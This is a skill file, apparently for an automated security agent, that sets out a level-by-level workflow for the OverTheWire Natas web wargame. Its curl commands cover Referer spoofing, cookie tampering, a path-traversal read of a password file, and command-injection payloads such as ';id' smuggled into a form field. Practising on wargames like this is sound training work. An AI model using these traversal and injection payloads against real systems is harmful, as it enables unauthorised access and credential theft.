---
id: overthewire-natas-workflow
name: OverTheWire Natas workflow
description: Level-progression workflow for the Natas web wargame - HTTP basic auth, source inspection, robots.txt, Referer checks, cookie tampering, LFI, command injection, argument injection, and XOR.
category: labs
triggers: [overthewire, natas, wargame, web levels, http auth]
tools: [curl, base64, python3, openssl]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 60
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: []
references: []
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# OverTheWire Natas workflow

Reference workflow. Credentials are supplied through environment variables so no
password is stored in this skill.

## Steps

### 1. Authenticate and fetch the level page

```bash
: "${NATAS_USER:?set NATAS_USER, e.g. natas0}"
: "${NATAS_PASS:?set NATAS_PASS to the current level password}"
curl -s -i -u "$NATAS_USER:$NATAS_PASS" "http://{target}/" | head -60
```

### 2. Inspect source, comments, and hidden files

```bash
curl -s -u "$NATAS_USER:$NATAS_PASS" "http://{target}/" | sed -n '1,240p'
curl -s -u "$NATAS_USER:$NATAS_PASS" "http://{target}/robots.txt"
curl -s -u "$NATAS_USER:$NATAS_PASS" "http://{target}/s3cr3t/"
```

### 3. Bypass client-side and Referer checks

```bash
curl -s -u "$NATAS_USER:$NATAS_PASS" -H 'Referer: http://{target}/' "http://{target}/"
curl -s -u "$NATAS_USER:$NATAS_PASS" -H 'Origin: http://{target}' "http://{target}/"
```

### 4. Decode and tamper with cookies

```bash
curl -s -i -u "$NATAS_USER:$NATAS_PASS" "http://{target}/" | grep -i set-cookie
python3 -c "import base64; print(base64.b64decode('<cookie-value>'))" 2>/dev/null || true
curl -s -u "$NATAS_USER:$NATAS_PASS" -b 'loggedin=1' "http://{target}/"
```

### 5. Test file inclusion

```bash
curl -s -u "$NATAS_USER:$NATAS_PASS" "http://{target}/?page=../../../../etc/natas_webpass/$NATAS_USER"
```

### 6. Test command and argument injection

```bash
curl -s -u "$NATAS_USER:$NATAS_PASS" --data-urlencode 'needle=;id' "http://{target}/"
curl -s -u "$NATAS_USER:$NATAS_PASS" --data-urlencode 'needle=|id' "http://{target}/"
```

### 7. Decode XOR-obfuscated output

```bash
python3 - <<'PY'
data = bytes.fromhex('<hex>')
key = b'<key>'
print(bytes(b ^ key[i % len(key)] for i, b in enumerate(data)))
PY
```

## Expected

Each level's secret is recovered and used as the next level password. Values are
not stored in this skill.
